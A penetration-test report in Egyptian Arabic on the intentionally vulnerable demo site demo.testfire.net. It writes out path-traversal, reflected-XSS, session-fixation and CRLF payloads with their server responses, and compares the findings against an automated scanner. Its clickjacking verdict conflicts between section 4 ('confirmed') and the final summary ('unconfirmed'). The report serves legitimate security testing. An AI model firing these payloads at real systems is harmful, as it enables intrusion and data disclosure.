# demo.testfire.net — المحاولة 5 من 5 (black-box، read-only)

**التاريخ:** 2026-10-29 · **الوضع:** read-only بالكامل (`GET` فقط) · **pacing:**
~1 طلب/ثانية · **صفر mutation · صفر OAST · صفر 429.**

نقطة البداية: الـ48 مسار من المحاولة 4 + كل فورم/بارامتر ظهر في الـcaptures،
من غير أي قائمة أهداف مسبقة. كل ادّعاء تحت له طلب ورد محفوظ.

---

## 1. Path traversal / قراءة ملفات — **مؤكد**

| الطلب | الرد |
|---|---|
| `GET /index.jsp?content=../WEB-INF/web.xml` | **200** · 14471 بايت · يحتوي `<?xml …?><web-app …>` و`<servlet-name>AltoroAPI</servlet-name>` و`<servlet-class>org.glassfish.jersey.servlet.ServletContainer</servlet-class>` |
| `GET /WEB-INF/web.xml` (مباشر) | **404** · 6922 بايت · مفيش `<web-app` |

**ليه ده دليل قاطع:** محتوى `web.xml` مش أي حاجة حقنّاها في الطلب — فيه أسماء
servlets وclass names من التطبيق. والملف مش متاح مباشرة (404)، فالوصول حصل
عبر `content=../` في `index.jsp`. النوع: **CWE-22** (path traversal → file
disclosure).

**الأثر:** كشف إعدادات التطبيق (servlet/filter mappings، الـAPI servlet). نفس
المدخل بيقرأ أي ملف تحت جذر الـwebapp (مش برّه الجذر: `../../../../etc/passwd`
بيرجع 500).

## 2. Reflected XSS — **مؤكدان** (وتصحيح: `index.jsp` HTML injection فقط)

| # | الطلب | الدليل |
|---|---|---|
| 1 | `GET /util/serverStatusCheckService.jsp?HostName=<script>udjat(3)</script>` | **200** · `Content-Type: text/html` · الجسم `{ "HostName": "<script>udjat(3)</script>", "HostStatus": "OK" }` — السكربت **خام** (اتأكد مع `<svg onload=…>` كذلك) |
| 2 | `GET /search.jsp?query=<script>udjat(2)</script>` | `<p>No results were found for the query:<br /><br /> <script>udjat(2)</script>` — الوسم **خام** (واتأكد مع `<svg onload=…>`) |

### تصحيح ادّعاء سابق: `index.jsp?content` = HTML injection مش XSS

الادّعاء الأول كان مبنيًا على إن `<b>udjat</b>` رجع **خام**:

```
<p>Failed due to The requested resource (/static/<b>udjat</b>) is not available</p>
```

لكن ده يثبت غياب الـencoding، مش غياب فلترة الوسوم. فحص لاحق بنفس المدخل:

| payload | الرد |
|---|---|
| `<b>udjat</b>` | 200 · 6915 بايت · الوسم خام في نفس الـ`<p>` |
| `<script>udjat(1)</script>` | 200 · **6853** بايت · **صفر انعكاس** (الصفحة الافتراضية) |
| `<svg onload=udjat(1)>` | 200 · **6853** بايت · **صفر انعكاس** |

يعني فيه فلتر بيسقط الوسوم التنفيذية ويرجّع الصفحة الافتراضية. التصنيف الصح:
**HTML injection محدود** (وسوم غير تنفيذية زي `<b>`)، و**XSS غير مؤكد** —
مسجّل كـTF-7-تصحيح، ومش محسوب في رقم الثغرات.

**XSS #2 أخطر من شكلها:** الـendpoint مش في الـ48 مسار — اتلقى من قراءة
`checkSiteStatus()` في `/status_check.jsp` اللي بينادي
`util/serverStatusCheckService.jsp?HostName=`. و`Content-Type` بتاع الرد
`text/html`، فأي `<script>` فيه بيتنفّذ في المتصفح.

**ملاحظة:** نفس الصفحة بتعمل `eval('('+responseText+')')` على الرد — sink
إضافي، لكن القيمة اللي بتوصلها ثابتة (`'AltoroMutual'`) مش من الـURL، فمش
مستغلها لوحدها؛ الـXSS المثبت هو انعكاس الـendpoint نفسه.

## 3. Swagger / API spec مكشوف — **مؤكد (info disclosure)**

- `GET /swagger/index.html` → 200 (Swagger UI).
- `GET /swagger/properties.json` → **200 application/json** بدون أي مصادقة.
  OpenAPI 2.0، basePath `/api`، وفيه: `/account`, `/account/{accountNo}`,
  `/account/{accountNo}/transactions`, `/transfer`, `/admin/addUser`,
  `/admin/changePassword`, `/feedback/{feedbackId}` …
- **الـAPI نفسه محمي:** `/api/account`, `/api/account/800000`,
  `/api/feedback/1`, و`Authorization: Bearer null` كلهم **401**
  (`loggedIn=false Please log in first`).

الحكم: كشف خريطة الـAPI (وأسماء عمليات إدارية) بدون مصادقة — **منخفض/متوسط**،
مش تجاوز مصادقة.## 4. Clickjacking — **مؤكد لاحقًا بـPlaywright**

`GET /login.jsp`: `X-Frame-Options` **غائب**، `Content-Security-Policy`
**غائب**، `X-Content-Type-Options` **غائب**، `Cache-Control` **غائب**، ومفيش
frame-buster JS.

**تحديث:** الاختبار الفعلي اتعمل بـPlaywright — الصفحة اتحمّلت كاملة جوه iframe
من أصل مختلف، صفر رفض في الـconsole، والـ`top.location` ما اتغيرش. الدليل في
`CLICKJACKING-EVIDENCE.md`. الحكم النهائي: **مؤكد (متوسط)**.

## 5. الجلسات — **مفحوصة ومرفوضة**

- **Session fixation:** إرسال `Cookie: JSESSIONID=UDJATFIXATION…` على
  `/login.jsp` → السيرفر **أصدر ID جديد** ولم يتبنَّ القيمة. مرفوض.
- الكوكي: `JSESSIONID=…; Path=/; HttpOnly` — مفيش `Secure` (الموقع HTTP أصلًا)
  ومفيش `SameSite`. ملاحظة hygiene مش finding بحد ذاتها.

## 6. فحوصات رجعت سلبية (مسجلة، مش مخفية)

| الفحص | النتيجة |
|---|---|
| `Privacypolicy.jsp?template=../../etc/passwd` | 404 (الصفحة نفسها 404) |
| `default.jsp?content=…` | 404 |
| `survey_questions.jsp?step=<canary>` | 200 · مفيش انعكاس |
| `disclaimer.htm?url=https://udjat.invalid/x` | 200 · مفيش Location ومفيش الرابط → اقتراح open-redirect غير مدعوم |
| `search.jsp?query=test'` vs `test` | 200 · 6974 vs 6973 (فرق علامة الاقتباس) · صفر SQL error → مفيش إشارة SQLi |
| `HostName` مع `\r\n` | السيرفر شال CRLF · مفيش header injection |
| `/api/account` بدون توثيق أو بـ`Bearer null` | 401 |

## 7. مقارنة مع الأداة

| الحقيقة | الأداة |
|---|---|
| XSS على `index.jsp?content` | ⚠️ اقترحت dalfox — الـparam بينعكس، لكن الوسوم التنفيذية متفلترة (HTML injection فقط) |
| XSS على `search.jsp?query` | ✅ اقترحت dalfox (بعد إصلاح الـqueue) |
| **Path traversal على `index.jsp?content`** | ❌ مفيش lfi — `_LFI_INPUTS` مش فيها `content` |
| XSS على `util/serverStatusCheckService.jsp` | ❌ الـendpoint مش في الـcrawl (مكتشف من JS يدويًا) |
| Swagger/API spec مكشوف | ❌ مفيش playbook لكشف spec |
| LFI على `Privacypolicy.jsp?template` | ⚠️ اقتراح على صفحة 404 — FP |

## 8. الحالة النهائية للهدف

**مؤكد بدرجة عالية:** path traversal/file read (CWE-22)، reflected XSS ×2
(`util/serverStatusCheckService.jsp?HostName` و`search.jsp?query`)، وكشف
Swagger spec. **HTML injection محدود** على `index.jsp?content` (وسوم تنفيذية
متفلترة — مش XSS).

**غير مؤكد:** clickjacking (دليل headers فقط)، وأي حاجة محتاجة POST
(`sendFeedback`/`cfile`، `/transfer`، `/admin/*`).

**مفحوص ومرفوض:** session fixation، API auth bypass، CRLF، LFI على
Privacypolicy، SQLi على search، open redirect على disclaimer.
